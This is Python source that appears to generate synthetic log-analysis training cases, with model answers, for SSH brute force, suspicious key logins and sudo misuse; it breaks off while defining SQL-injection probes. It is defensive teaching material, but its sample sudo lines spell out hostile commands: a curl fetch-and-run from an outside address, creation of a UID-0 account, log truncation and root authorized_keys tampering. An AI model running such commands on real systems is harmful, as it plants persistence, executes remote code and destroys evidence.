"""Simulated log scenarios for the sft_v0.3 log-analysis family.

Each scenario builds structured events, renders them into log lines **from the formats
recorded in data/knowledge/log_format_ledger.json** (sshd's printf formats, nginx's
"combined" format, sudo's field layout, Windows Security field names), and computes the
answer from the same events. Counts, times, addresses and outcomes in an answer are
therefore those of the log in its prompt; `tests/test_log_family_v3.py` re-parses the
rendered lines independently and checks them against the answers.

Field meanings the answers state (NTSTATUS names, logon types, which 4740 field names the
caller computer, 4732's "-" MemberName, 4648's subject vs target) come from the ledger.

Scenarios avoid the findings the benchmarks test (see `RESERVED_FINDINGS`) and never
reuse an IP address or account name that appears in a benchmark.
"""

from __future__ import annotations

import base64
import datetime as dt
import hashlib
import json
import random
import re
from collections.abc import Callable
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

from gemma_cyber.knowledge.attack_index import AttackIndex

_ROOT = Path(__file__).resolve().parents[3]
LEDGER_PATH = _ROOT / "data/knowledge/log_format_ledger.json"
BENCHMARKS = sorted((_ROOT / "data/evaluation").glob("benchmark_v*.jsonl"))

#: Benchmark findings no scenario may teach (item -> finding).
RESERVED_FINDINGS: dict[str, str] = {
    "v2 log-0101": "one source guessing many invalid SSH usernames",
    "v1 log-0002": "a burst of 4625 for many usernames from one source",
    "v2 log-0102": "4624 type 3 + 4672 for a privileged account at night",
    "v2 log-0103": "path traversal to /etc/passwd in an access log",
    "v2 log-0104": "forced browsing of admin paths, mostly 404",
    "v2 log-0105": "an Office application spawning a shell",
    "v2 log-0106": "log injection through a newline in input",
    "v2 log-0107": "Kerberoasting: a burst of RC4 4769 requests",
    "v2 evi-0101..0106": "impossible travel, regsvr32 scriptlets, timestomping, VPN vs badge, "
                         "archive-then-exfiltrate, a large scripted upload",
    "v1/v2 privesc": "SUID-root binaries, sudo NOPASSWD shell escapes",
}

MONTHS = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"]

# Name pools. None of these occurs in any benchmark (tests/test_log_family_v3.py).
PEOPLE = ["rpatel", "lnguyen", "tokafor", "msato", "egarcia", "hschmidt", "abello",
          "dmurphy", "ykowalski", "sfernandes", "cdubois", "nali", "jlindqvist", "pmoreau",
          "vrossi", "kadeyemi", "bhalvorsen", "tmwangi", "gkaur", "oyilmaz", "fbrennan",
          "wcheung", "ichikwanha", "zpetrov"]
LINUX_HOSTS = ["bastion-02", "build-07", "web-eu-2", "db-replica-3", "ci-runner-5",
               "jump-ams-1", "media-proc-4", "api-node-9", "metrics-1", "sftp-edge-2"]
SERVICE_USERS = ["root", "postgres", "jenkins", "ubuntu", "ansible"]
WIN_WS = ["WS-FIN-014", "WS-ENG-221", "LT-HR-033", "WS-OPS-107", "LT-SALES-058",
          "WS-LEGAL-009", "LT-ENG-310", "WS-MKT-042", "LT-FIN-077", "WS-SUP-118"]
WIN_SRV = ["SRV-FILE-02", "SRV-APP-11", "SRV-PRN-03", "SRV-SQL-07", "SRV-WEB-04",
           "SRV-BI-01", "SRV-HV-06", "SRV-ERP-02"]
WIN_DC = ["DC02", "DC03", "DC-EU-1"]
WIN_PROXIED = ["SRV-MAIL-01", "SRV-ADFS-01", "SRV-RDGW-01"]
#: what usually sits behind lockouts relayed by each kind of server
RELAY_TYPICAL = {
    "SRV-MAIL-01": "a phone still syncing mail with an old password",
    "SRV-ADFS-01": "an app or device still signing in to a federated service with an old "
                   "password",
    "SRV-RDGW-01": "a saved Remote Desktop connection with an old password",
}


def load_log_ledger(path: str | Path | None = None) -> dict[str, Any]:
    with open(path or LEDGER_PATH, encoding="utf-8") as fh:
        ledger: dict[str, Any] = json.load(fh)
    failed = [k for k, v in ledger["checks"].items() if not v]
    if failed:
        raise ValueError(f"log ledger has failed checks: {failed}")
    return ledger


def benchmark_text() -> str:
    return "\n".join(p.read_text(encoding="utf-8") for p in BENCHMARKS)


@dataclass
class LogCase:
    id: str
    kind: str
    source: str  # sshd | sudo | nginx | windows
    context: str
    lines: list[str]
    task: str
    answer: str
    facts: dict[str, Any]
    techniques: list[str] = field(default_factory=list)
    difficulty: str = "intermediate"

    @property
    def prompt(self) -> str:
        ctx = f"{self.context}\n\n" if self.context else ""
        return f"{ctx}Log:\n```\n" + "\n".join(self.lines) + f"\n```\nTask: {self.task}"


# ----------------------------------------------------------------------------------
# rendering (formats from the ledger only)
# ----------------------------------------------------------------------------------

class Render:
    def __init__(self, ledger: dict[str, Any]) -> None:
        self.L = ledger

    @staticmethod
    def syslog_ts(t: dt.datetime) -> str:
        return f"{MONTHS[t.month - 1]} {t.day:>2} {t:%H:%M:%S}"

    def sshd(self, t: dt.datetime, host: str, pid: int, *, accepted: bool, method: str,
             user: str, ip: str, port: int, invalid: bool = False, key: str | None = None) -> str:
        msg = self.L["sshd"]["auth_format"] % (
            "Accepted" if accepted else "Failed", method, "", "",
            "invalid user " if invalid else "", user, ip, port,
            ": " if key else "", key or "")
        return f"{self.syslog_ts(t)} {host} sshd[{pid}]: {msg}"

    def sudo(self, t: dt.datetime, host: str, user: str, *, tty: str, pwd: str, command: str,
             runuser: str = "root", reason: str | None = None) -> str:
        f_tty, f_pwd, f_user, f_cmd = self.L["sudo"]["fields"]
        rest = (f"{reason} ; " if reason else "") + (f_tty % tty) + (f_pwd % pwd) \
            + (f_user % runuser) + (f_cmd % command)
        return f"{self.syslog_ts(t)} {host} sudo: " + str(self.L["sudo"]["line"] % (user, rest))

    def sudo_bad_password(self, n: int) -> str:
        base = str(self.L["sudo"]["incorrect_attempts"] % n)
        return base + ("s" if n != 1 else "")

    def nginx(self, t: dt.datetime, ip: str, request: str, status: int, size: int, ua: str,
              referer: str = "-") -> str:
        time_local = self.L["nginx"]["time_local"] % (
            t.day, MONTHS[t.month - 1], t.year, t.hour, t.minute, t.second, "+", 0, 0)
        values = {"remote_addr": ip, "remote_user": "-", "time_local": time_local,
                  "request": request, "status": str(status), "body_bytes_sent": str(size),
                  "http_referer": referer, "http_user_agent": ua}
        return re.sub(r"\$(\w+)", lambda m: values[m.group(1)], self.L["nginx"]["combined"])

    def win(self, t: dt.datetime, computer: str, eid: str, **fields: str) -> str:
        known = self.L["windows_events"][eid]["fields"]
        for name in fields:
            if name not in known:
                raise ValueError(f"{name} is not a field of event {eid}")
        kv = " ".join(f"{k}={v}" for k, v in fields.items())
        return f"{t:%Y-%m-%dT%H:%M:%SZ} {computer} EventID={eid} {kv}"

    def status(self, name: str) -> str:
        return str(self.L["ntstatus"][name])

    def logon_type(self, name: str) -> int:
        return int(self.L["logon_types"][name])

    def title(self, eid: str) -> str:
        return str(self.L["windows_events"][eid]["title"])


# ----------------------------------------------------------------------------------
# helpers
# ----------------------------------------------------------------------------------

class Pools:
    """Addresses and names for one case, never ones a benchmark uses."""

    def __init__(self, rng: random.Random, banned_ips: set[str]) -> None:
        self.rng = rng
        self.banned = banned_ips
        self.used: set[str] = set()

    def _fresh(self, make: Callable[[], str]) -> str:
        for _ in range(1000):
            v = make()
            if v not in self.banned and v not in self.used:
                self.used.add(v)
                return v
        raise RuntimeError("address pool exhausted")

    def ext(self) -> str:
        net = self.rng.choice(["192.0.2", "198.51.100", "203.0.113"])
        return self._fresh(lambda: f"{net}.{self.rng.randint(2, 254)}")

    def internal(self) -> str:
        return self._fresh(lambda: f"10.{self.rng.randint(20, 60)}.{self.rng.randint(1, 30)}"
                                   f".{self.rng.randint(2, 254)}")

    def port(self) -> int:
        return self.rng.randint(32768, 60999)

    def pid(self) -> int:
        return self.rng.randint(1200, 98000)


def _start(rng: random.Random, hour: tuple[int, int] = (0, 23)) -> dt.datetime:
    return dt.datetime(2026, rng.randint(1, 11), rng.randint(1, 28),
                       rng.randint(*hour), rng.randint(0, 59), rng.randint(0, 59))


def _hms(t: dt.datetime) -> str:
    return f"{t:%H:%M:%S}"


def _dur(a: dt.datetime, b: dt.datetime) -> str:
    s = int((b - a).total_seconds())
    if s < 120:
        return f"{s} seconds"
    return f"{s // 60} minutes" if s % 60 < 30 else f"{s // 60 + 1} minutes"


def _plural(n: int, word: str) -> str:
    return f"{n} {word}" + ("" if n == 1 else "s")


def _tech(index: AttackIndex, *ids: str) -> str:
    out = []
    for tid in ids:
        if tid.startswith("TA"):
            out.append(f"{tid} ({index.tactics[tid]})")
        else:
            m = index.get(tid)
            if m is None:
                raise ValueError(tid)
            out.append(f"{tid} ({m.name})")
    return ", ".join(out)


def _fingerprint(rng: random.Random) -> str:
    raw = hashlib.sha256(rng.randbytes(32)).digest()
    return "SHA256:" + base64.b64encode(raw).decode().rstrip("=")


def _sid(rng: random.Random, rid: int, machine: tuple[int, int, int] | None = None) -> str:
    a, b, c = machine or (rng.randint(10**9, 4 * 10**9), rng.randint(10**9, 4 * 10**9),
                          rng.randint(10**8, 4 * 10**9))
    return f"S-1-5-21-{a}-{b}-{c}-{rid}"


def _gaps(stamps: list[dt.datetime]) -> str:
    """'every 11-15 minutes' style summary of the gaps between consecutive events."""
    mins = [round((b - a).total_seconds() / 60) for a, b in zip(stamps, stamps[1:], strict=False)]
    lo, hi = min(mins), max(mins)
    return f"every {lo} minutes" if lo == hi else f"every {lo}–{hi} minutes"


def _choose(rng: random.Random, options: list[str]) -> str:
    return options[rng.randrange(len(options))]


# ----------------------------------------------------------------------------------
# sshd
# ----------------------------------------------------------------------------------

def ssh_distributed(i: int, rng: random.Random, R: Render, P: Pools, X: AttackIndex) -> LogCase:
    host, user = rng.choice(LINUX_HOSTS), SERVICE_USERS[i % len(SERVICE_USERS)]
    success = i % 3 == 0
    ips = [P.ext() for _ in range(rng.randint(6, 9))]
    attempts = [ip for ip in ips for _ in range(rng.choice([1, 1, 2]))]
    rng.shuffle(attempts)
    t = _start(rng)
    lines, fails, times = [], 0, []
    for ip in attempts:
        t += dt.timedelta(seconds=rng.randint(35, 260))
        lines.append(R.sshd(t, host, P.pid(), accepted=False, method="password", user=user,
                            ip=ip, port=P.port()))
        fails += 1
        times.append(t)
    win: str | None = None
    if success:
        win = rng.choice(ips[:-1])
        t += dt.timedelta(seconds=rng.randint(40, 200))
        lines.append(R.sshd(t, host, P.pid(), accepted=True, method="password", user=user,
                            ip=win, port=P.port()))
    per_ip = max(attempts.count(ip) for ip in ips)
    a = (f"**Pattern:** distributed password guessing against `{user}` on {host}: "
         f"{fails} failed password attempts from {len(ips)} different addresses between "
         f"{_hms(times[0])} and {_hms(times[-1])}, "
         + ("each trying once" if per_ip == 1 else f"none trying more than {per_ip} times")
         + ". Spreading the attempts over many sources keeps each "
         "one under per-address thresholds such as fail2ban's.\n\n")
    if win is not None:
        prior = attempts.count(win)
        a += (f"**Critical event:** at {_hms(t)} `Accepted password for {user} from {win}` — "
              f"{win} is one of the guessing sources ({_plural(prior, 'failed attempt')} "
              f"earlier), so a guessed password worked. Treat {host} as compromised.\n\n"
              f"**ATT&CK:** {_tech(X, 'T1110.001')}, then {_tech(X, 'T1078.003')} for the "
              f"login.\n\n"
              f"**Next steps:** end {user}'s sessions from {win} and isolate {host}; rotate "
              f"the {user} password; review what the session ran (auditd, process "
              f"accounting — shell history can be erased); look for persistence "
              f"(`~/.ssh/authorized_keys`, cron, systemd units, new accounts); then set "
              f"`PasswordAuthentication no`"
              + (" and `PermitRootLogin prohibit-password` or `no`." if user == "root" else ".")
              )
    else:
        a += (f"**Outcome in this excerpt:** no `Accepted` line — none of these attempts "
              f"succeeded. That covers only these lines: check the rest of the auth log and "
              f"`last` for logins from these addresses.\n\n"
              f"**ATT&CK:** {_tech(X, 'T1110.001')}.\n\n"
              f"**Next steps:** set `PasswordAuthentication no` (keys only) or allow "
              f"passwords only from known networks"
              + (", and `PermitRootLogin prohibit-password`" if user == "root" else "")
              + "; blocking addresses one by one helps little when the sources rotate.")
    task = _choose(rng, ["Characterize this activity and say whether any attempt succeeded.",
                         "Is this host compromised? Support your answer from the log.",
                         "Summarize the attack pattern and recommend containment."])
    return LogCase(f"v3-log-ssh-distributed-{i:02d}", "ssh-distributed", "sshd",
                   f"auth.log from {host}, which accepts SSH from the internet.", lines, task, a,
                   {"user": user, "fails": fails, "sources": len(ips), "success_ip": win},
                   ["T1110.001"] + (["T1078.003"] if success else []))


def ssh_success_context(i: int, rng: random.Random, R: Render, P: Pools,
                        X: AttackIndex) -> LogCase:
    host, user = rng.choice(LINUX_HOSTS), PEOPLE[(i * 5) % len(PEOPLE)]
    usual = P.internal()
    variant = ("typo", "guessed", "other-source")[i % 3]
    t = _start(rng, (7, 19))
    lines: list[str] = []
    if variant == "typo":
        n = rng.choice([1, 2])
        for _ in range(n):
            t += dt.timedelta(seconds=rng.randint(4, 12))
            lines.append(R.sshd(t, host, P.pid(), accepted=False, method="password", user=user,
                                ip=usual, port=P.port()))
        first = t
        t += dt.timedelta(seconds=rng.randint(5, 20))
        lines.append(R.sshd(t, host, P.pid(), accepted=True, method="password", user=user,
                            ip=usual, port=P.port()))
        a = (f"**Assessment:** consistent with a mistyped password, not an attack: "
             f"{_plural(n, 'failure')} from {usual} — {user}'s usual address — then "
             f"`Accepted password` from the same address {int((t - first).total_seconds())} "
             f"seconds later. A guessing attack would show many failures, usually from "
             f"elsewhere.\n\n"
             f"**What the log does not show:** who typed the password. A stolen password "
             f"used from {user}'s own machine would look the same, so if {user} denies "
             f"this login, treat it as a compromise.\n\n"
             f"**ATT&CK:** none — nothing here indicates malicious activity.\n\n"
             f"**Next steps:** none beyond normal monitoring; moving {user} to key-based "
             f"login removes password guessing as a risk.")
        facts: dict[str, Any] = {"fails": n, "success_ip": usual, "fail_ips": [usual]}
        tech: list[str] = []
    else:
        attacker = P.ext()
        n = rng.randint(9, 13)
        fail_times = []
        for _ in range(n):
            t += dt.timedelta(seconds=rng.randint(6, 30))
            fail_times.append(t)
            lines.append(R.sshd(t, host, P.pid(), accepted=False, method="password", user=user,
                                ip=attacker, port=P.port()))
        first_fail, last_fail = fail_times[0], fail_times[-1]
        src = attacker if variant == "guessed" else usual
        t += dt.timedelta(seconds=rng.randint(20, 90) if variant == "guessed"
                          else rng.randint(300, 1500))
        lines.append(R.sshd(t, host, P.pid(), accepted=True, method="password", user=user,
                            ip=src, port=P.port()))
        if variant == "guessed":
            a = (f"**Finding:** password guessing against `{user}` from {attacker} — "
                 f"{n} failures between {_hms(first_fail)} and {_hms(last_fail)} — "
                 f"followed at {_hms(t)} by "
                 f"`Accepted password for {user} from {attacker}`. The guessing succeeded; "
                 f"{attacker} is not {user}'s usual address ({usual}).\n\n"
                 f"**ATT&CK:** {_tech(X, 'T1110.001')}, then {_tech(X, 'T1078.003')}.\n\n"
                 f"**Next steps:** kill the session from {attacker} and block it; lock or "
                 f"reset {user}'s password and tell them; review the session's commands and "
                 f"check for persistence ({user}'s `authorized_keys`, crontab, new "
                 f"accounts); disable password authentication on {host}.")
            tech = ["T1110.001", "T1078.003"]
        else:
            a = (f"**Finding:** {n} failed password attempts for `{user}` from {attacker} "
                 f"({_hms(first_fail)}–{_hms(last_fail)}). The successful login at "
                 f"{_hms(t)} came from {usual}, {user}'s usual address — not from "
                 f"{attacker}. The success is not evidence that the guessing worked.\n\n"
                 f"**Still to check:** that the {usual} session really was {user}; whether "
                 f"{attacker} tried other accounts or hosts.\n\n"
                 f"**ATT&CK:** {_tech(X, 'T1110.001')}, unsuccessful in these lines.\n\n"
                 f"**Next steps:** block or rate-limit {attacker}; since {user}'s password "
                 f"is being targeted, move the account to key-based login.")
            tech = ["T1110.001"]
        facts = {"fails": n, "success_ip": src, "fail_ips": [attacker]}
    task = _choose(rng, ["Did anyone other than the account owner log in? Explain.",
                         "Assess these entries: benign or malicious?",
                         "What happened here, and what should be done?"])
    ctx = f"auth.log from {host}. {user} normally connects from {usual}."
    return LogCase(f"v3-log-ssh-context-{i:02d}", f"ssh-{variant}", "sshd", ctx, lines, task,
                   a, {"user": user, **facts}, tech)


def ssh_publickey(i: int, rng: random.Random, R: Render, P: Pools, X: AttackIndex) -> LogCase:
    host, user = rng.choice(LINUX_HOSTS), PEOPLE[(i * 7 + 3) % len(PEOPLE)]
    usual, fp_on_file = P.internal(), _fingerprint(rng)
    variant = ("new-source", "new-key", "routine")[i % 3]
    t = _start(rng, (8, 17))
    lines = [R.sshd(t, host, P.pid(), accepted=True, method="publickey", user=user, ip=usual,
                    port=P.port(), key=f"ED25519 {fp_on_file}")]
    t2 = t + dt.timedelta(days=rng.randint(1, 4), hours=rng.randint(0, 5),
                          minutes=rng.randint(1, 59), seconds=rng.randint(1, 59))
    if variant == "routine":
        src, fp = usual, fp_on_file
    elif variant == "new-source":
        src, fp = P.ext(), fp_on_file
    else:
        src, fp = P.ext(), _fingerprint(rng)
        t2 = t2.replace(hour=rng.choice([1, 2, 3, 4]))
    lines.append(R.sshd(t2, host, P.pid(), accepted=True, method="publickey", user=user,
                        ip=src, port=P.port(), key=f"ED25519 {fp}"))
    when = f"{MONTHS[t2.month - 1]} {t2.day} {_hms(t2)}"
    if variant == "routine":
        a = (f"**Assessment:** routine. Both logins use the key on file (`{fp_on_file}`) "
             f"from {user}'s usual address {usual}.\n\n**ATT&CK:** none.\n\n"
             f"**Next steps:** nothing to do; key reviews like this one are what make a "
             f"change stand out.")
        tech: list[str] = []
    elif variant == "new-source":
        a = (f"**Assessment:** the key is the one on file (same fingerprint `{fp}`); only "
             f"the source changed — {src} on {when}, instead of {usual}. That fits travel or "
             f"a new network, and it also fits a stolen private key: the log cannot tell "
             f"them apart.\n\n"
             f"**ATT&CK:** none established; if {user} did not log in, "
             f"{_tech(X, 'T1078.003')} with a stolen key.\n\n"
             f"**Next steps:** ask {user} to confirm the {when} login. If it wasn't them, "
             f"remove that key from `~/.ssh/authorized_keys`, have them generate a new one, "
             f"and investigate {host} as compromised.")
        tech = []
    else:
        a = (f"**Finding:** the {when} login from {src} used a key whose fingerprint "
             f"(`{fp}`) is not the one on file (`{fp_on_file}`). sshd accepted it, so "
             f"something sshd consults authorizes that key — most likely it was added to "
             f"`{user}`'s `~/.ssh/authorized_keys` after the review, but sshd also reads "
             f"`~/.ssh/authorized_keys2` by default and can be configured with other "
             f"`AuthorizedKeysFile` paths or an `AuthorizedKeysCommand`. Either way an "
             f"unreviewed key was used at {t2:%H:%M} from an outside address: treat it as "
             f"possible persistence until it is explained.\n\n"
             f"**ATT&CK:** if the key was added to an authorized-keys file, "
             f"{_tech(X, 'T1098.004')}.\n\n"
             f"**Next steps:** run `sshd -T` to see which key sources are active; compare "
             f"`authorized_keys` (and `authorized_keys2`) with the reviewed copy and note "
             f"their modification times; find what wrote the key (auditd, sudo log, the "
             f"session that preceded it); remove the unknown key, review the {src} session, "
             f"and treat {host} as compromised until the key is explained.")
        tech = ["T1098.004"]
    task = _choose(rng, ["Compare the two logins. Is the second one a concern?",
                         "Assess the most recent login against the key on file.",
                         "Is there anything suspicious about these key-based logins?"])
    ctx = (f"auth.log from {host}. At the last access review {user} had one key in "
           f"`authorized_keys`: ED25519 {fp_on_file}.")
    return LogCase(f"v3-log-ssh-key-{i:02d}", f"ssh-key-{variant}", "sshd", ctx, lines, task,
                   a, {"user": user, "source": src, "same_key": fp == fp_on_file}, tech,
                   difficulty="advanced")


# ----------------------------------------------------------------------------------
# sudo
# ----------------------------------------------------------------------------------

_DENIED_CMDS = [
    ("/bin/bash", "a root shell"),
    ("/usr/bin/cat /etc/shadow", "the password hashes in /etc/shadow"),
    ("/usr/bin/su -", "a root login via su"),
    ("/usr/bin/vi /etc/sudoers", "editing the sudoers policy"),
    ("/usr/bin/systemctl stop auditd", "stopping the audit daemon"),
    ("/usr/sbin/visudo", "editing the sudoers policy"),
]


def sudo_denied(i: int, rng: random.Random, R: Render, P: Pools, X: AttackIndex) -> LogCase:
    host = rng.choice(LINUX_HOSTS)
    user, admin = PEOPLE[(i * 3 + 1) % len(PEOPLE)], PEOPLE[(i * 3 + 11) % len(PEOPLE)]
    tty, tty_admin = f"pts/{rng.randint(0, 4)}", f"pts/{rng.randint(5, 9)}"
    variant = ("not-in-sudoers", "bad-password")[i % 2]
    t = _start(rng)
    lines = [R.sudo(t, host, admin, tty=tty_admin, pwd=f"/home/{admin}",
                    command="/usr/bin/systemctl status nginx")]
    if variant == "not-in-sudoers":
        cmds = rng.sample(_DENIED_CMDS, rng.randint(2, 4))
        times = []
        for cmd, _ in cmds:
            t += dt.timedelta(seconds=rng.randint(20, 240))
            times.append(t)
            lines.append(R.sudo(t, host, user, tty=tty, pwd=f"/home/{user}", command=cmd,
                                reason=R.L["sudo"]["not_in_sudoers"]))
        listing = "; ".join(f"`{c}` ({why})" for c, why in cmds)
        a = (f"**Finding:** `{user}` is not in sudoers and tried {_plural(len(cmds), 'command')}"
             f" as root on {tty} between {_hms(times[0])} and {_hms(times[-1])}: {listing}. "
             f"sudo refused every one (`user NOT in sudoers`), so none ran.\n\n"
             f"**Why it matters:** a non-administrator reaching for root this way suggests "
             f"someone exploring with {user}'s access — possibly not {user}. The "
             f"`{admin}` entry is an ordinary administrator check and unrelated.\n\n"
             f"**ATT&CK:** attempted {_tech(X, 'TA0004')}; nothing succeeded.\n\n"
             f"**Next steps:** find how the {tty} session started (sshd lines for {user} "
             f"just before {_hms(times[0])}); ask {user}; review the rest of that session "
             f"for other escalation attempts (SUID files, writable cron or service files).")
        facts: dict[str, Any] = {"user": user, "denied": len(cmds), "ran": 0}
        tech: list[str] = []
    else:
        sensitive = i % 4 == 1
        cmd = "/usr/bin/cat /etc/shadow" if sensitive else rng.choice(
            ["/usr/bin/systemctl restart postgresql", "/usr/bin/apt-get upgrade",
             "/usr/bin/journalctl -u ssh --since today"])
        n_rounds = 1 if not sensitive else rng.choice([2, 3])
        first_bad = t + dt.timedelta(seconds=1)
        for k in range(n_rounds):
            t += dt.timedelta(seconds=rng.randint(30, 300))
            if k == 0:
                first_bad = t
            lines.append(R.sudo(t, host, user, tty=tty, pwd=f"/home/{user}", command=cmd,
                                reason=R.sudo_bad_password(3)))
        t += dt.timedelta(seconds=rng.randint(15, 120))
        lines.append(R.sudo(t, host, user, tty=tty, pwd=f"/home/{user}", command=cmd))
        if sensitive:
            a = (f"**Finding:** on {tty}, `{user}` failed sudo's password check "
                 f"{n_rounds} times (3 attempts each, the first at {_hms(first_bad)}) and "
                 f"then, at {_hms(t)}, ran `{cmd}` as root. {n_rounds * 3} wrong "
                 f"passwords followed by success, for a command that dumps every account's "
                 f"password hash, is not routine administration — it looks like someone in "
                 f"{user}'s session working out the password and then harvesting hashes for "
                 f"offline cracking.\n\n"
                 f"**ATT&CK:** {_tech(X, 'T1003.008')}.\n\n"
                 f"**Next steps:** confirm with {user} immediately; if it wasn't them, treat "
                 f"{user}'s password and every password hash on {host} as exposed: rotate "
                 f"them, end {user}'s sessions, and review how the {tty} session began.")
            tech = ["T1003.008"]
        else:
            a = ("**Assessment:** "
                 + _choose(rng, [
                     f"`{user}` is allowed sudo; one round of 3 wrong passwords, then `{cmd}` "
                     f"ran at {_hms(t)}. A mistyped password before an ordinary "
                     f"administrative command is routine.",
                     f"routine. `{user}` mistyped the sudo password (one round of 3), then "
                     f"ran `{cmd}` at {_hms(t)} — a normal maintenance command for an "
                     f"account that holds sudo rights.",
                 ])
                 + f" The `{admin}` entry is unrelated.\n\n"
                 f"**What the log does not show:** who was typing. If {user} shares the "
                 f"account or left a session open, check that this was them.\n\n"
                 f"**ATT&CK:** none — nothing here indicates misuse.\n\n"
                 f"**Next steps:** none required.")
            tech = []
        facts = {"user": user, "denied": 0, "ran": 1}
    task = _choose(rng, ["Explain what these sudo entries show.",
                         "Did anyone gain root here? Assess the risk.",
                         "Triage these sudo events."])
    return LogCase(f"v3-log-sudo-{variant}-{i:02d}", f"sudo-{variant}", "sudo",
                   f"auth.log lines from {host}, forwarded to the central log server.", lines,
                   task, a, facts, tech)


def _persistence_steps(rng: random.Random, P: Pools) -> list[tuple[list[str], str, str]]:
    svc = rng.choice(["dbus-cache", "net-helper", "sys-metrics", "update-notifierd"])
    acct = rng.choice(["sysupd", "backupd", "nscd2", "pkgmgr"])
    blob, cronf = rng.sample(["kworkerd", "x11cache", "sshd-update", "lib64util", "fontd"], 2)
    return [
        (["/usr/bin/mkdir -p /root/.ssh", "/usr/bin/tee -a /root/.ssh/authorized_keys"],
         "T1098.004", "appends its standard input to root's `authorized_keys` — if that was "
                      "a public key, whoever holds it can now SSH in as root"),
        ([f"/usr/bin/cp /tmp/.cache/{svc}.service /etc/systemd/system/{svc}.service",
          f"/usr/bin/systemctl enable --now {svc}.service"],
         "T1543.002", "copies a unit file staged in /tmp into the system directory, enables "
                      "it and starts it — read the unit to see what it runs, and as whom"),
        ([f"/usr/bin/crontab -u root /tmp/.{cronf}"],
         "T1053.003", "replaces root's crontab with a file from /tmp"),
        ([f"/usr/sbin/useradd -o -u 0 -g 0 -M -s /bin/bash {acct}", f"/usr/bin/passwd {acct}"],
         "T1136.001", f"creates `{acct}` with UID 0 — a second root account under another name"),
        (["/usr/bin/truncate -s 0 /var/log/auth.log", "/usr/bin/truncate -s 0 /var/log/syslog"],
         "T1070.002", "empties the local auth and system logs"),
        ([f"/usr/bin/curl -fsSL -o /tmp/.{blob} http://{P.ext()}/{blob}",
          f"/usr/bin/chmod +x /tmp/.{blob}", f"/tmp/.{blob}"],  # nosec B108 - log text
         "T1105", "downloads a file from an outside address and runs it as root"),
    ]


_PERSISTENCE = {"T1098.004", "T1543.002", "T1053.003", "T1136.001"}


def _aims(tids: set[str]) -> str:
    parts = []
    if tids & _PERSISTENCE:
        parts.append("setting up access that survives a password change")
    if "T1105" in tids:
        parts.append("running a program fetched from outside as root")
    if "T1070.002" in tids:
        parts.append("erasing the local record of the session")
    return " and ".join(parts)


_ROUTINE = ["/usr/bin/apt-get update", "/usr/bin/systemctl restart nginx",
            "/usr/bin/journalctl -u nginx --since today", "/usr/bin/df -h",
            "/usr/bin/tail -n 50 /var/log/syslog", "/usr/bin/systemctl status postgresql",
            "/usr/bin/du -sh /var/lib/docker"]


def sudo_session(i: int, rng: random.Random, R: Render, P: Pools, X: AttackIndex) -> LogCase:
    host, user = rng.choice(LINUX_HOSTS), PEOPLE[(i * 5 + 2) % len(PEOPLE)]
    tty = f"pts/{rng.randint(0, 6)}"
    steps = _persistence_steps(rng, P)
    benign = i % 6 == 5
    chosen = [] if benign else rng.sample(steps, 1 if i % 3 else 2)
    routine = rng.sample(_ROUTINE, rng.randint(2, 3))
    plan: list[tuple[str, str | None]] = [(c, None) for c in routine]
    for cmds, tid, _why in chosen:
        pos = rng.randint(1, len(plan))
        plan[pos:pos] = [(c, tid) for c in cmds]
    t = _start(rng)
    lines: list[str] = []
    bad: list[tuple[dt.datetime, str, str]] = []
    for cmd, step_tid in plan:
        t += dt.timedelta(seconds=rng.randint(15, 180))
        lines.append(R.sudo(t, host, user, tty=tty,  # log text, not a file the code opens
                            pwd="/tmp" if step_tid else f"/home/{user}",  # nosec B108
                            command=cmd))
        if step_tid is not None:
            bad.append((t, cmd, step_tid))
    ok = [c for c, step in plan if not step]
    if benign:
        a = (f"**Assessment:** routine administration. Every command `{user}` ran as root "
             f"on {tty} — {', '.join(f'`{c}`' for c in ok)} — is ordinary maintenance or "
             f"read-only inspection.\n\n**ATT&CK:** none.\n\n"
             f"**Next steps:** none, beyond confirming the work matches a ticket or "
             f"maintenance window if your process requires it.")
        tech: list[str] = []
    else:
        tids = {tid for _, tid, _ in chosen}
        bullets = []
        for cmds, tid, why in chosen:
            ts = [b[0] for b in bad if b[2] == tid]
            bullets.append(f"- {_hms(ts[0])}"
                           + (f"–{_hms(ts[-1])}" if len(ts) > 1 else "")
                           + f": {', '.join(f'`{c}`' for c in cmds)} — {why}. "
                             f"ATT&CK {_tech(X, tid)}.")
        extra = ""
        if any(tid == "T1098.004" for _, tid, _ in chosen):
            extra += (" sudo logs the command line, not the data piped into `tee`, so read "
                      "`/root/.ssh/authorized_keys` to see which key, if any, was added.")
        if any(tid == "T1070.002" for _, tid, _ in chosen):
            extra += (" The local logs were emptied, so this forwarded copy may be the only "
                      "record of the session: preserve it.")
        a = (f"**Suspicious entries** (`{user}` on {tty}):\n" + "\n".join(bullets) + "\n\n"
             f"**Routine entries:** {', '.join(f'`{c}`' for c in ok)} — cover for the "
             f"session or ordinary work.\n\n"
             f"**Assessment:** these are the commands of someone with root through "
             f"`{user}`'s sudo rights {_aims(tids)}. sudo records that it ran each one, not "
             f"whether it worked or what it changed, so confirm the changes on {host} — and "
             f"treat it as compromised until you have.{extra}"
             f"\n\n**Next steps:** isolate {host}; undo each change above after imaging it; "
             f"find how the {tty} session started and whether `{user}`'s credentials are "
             f"stolen; rotate them.")
        tech = [tid for _, tid, _ in chosen]
    task = _choose(rng, ["Review this sudo activity and flag anything malicious.",
                         "Which of these commands, if any, are a concern, and why?",
                         "Assess this administrator session."])
    return LogCase(f"v3-log-sudo-session-{i:02d}", "sudo-session", "sudo",
                   f"auth.log lines from {host}, forwarded to the central log server.", lines,
                   task, a, {"user": user, "suspicious": [c for _, c, _ in bad]}, tech,
                   difficulty="advanced" if len(chosen) > 1 else "intermediate")


# ----------------------------------------------------------------------------------
# nginx
# ----------------------------------------------------------------------------------

_SQLI_ENDPOINTS = [("/catalog/item", "id"), ("/api/v1/orders", "order"), ("/news/view", "article"),
                   ("/reports/export", "month"), ("/store/product", "sku"),
                   ("/support/ticket", "ref")]


def web_sqlmap(i: int, rng: random.Random, R: Render, P: Pools, X: AttackIndex) -> LogCase:
    ip, ua = P.ext(), R.L["user_agents"]["sqlmap"]
    path, param = rng.choice(_SQLI_ENDPOINTS)
    v = rng.randint(3, 900)
    n1, n2 = rng.randint(1000, 9999), rng.randint(1000, 9999)
    base = rng.randint(2400, 9800)
    quote_500 = i % 3 != 2
    bool_diff = i % 2 == 0
    probes = [
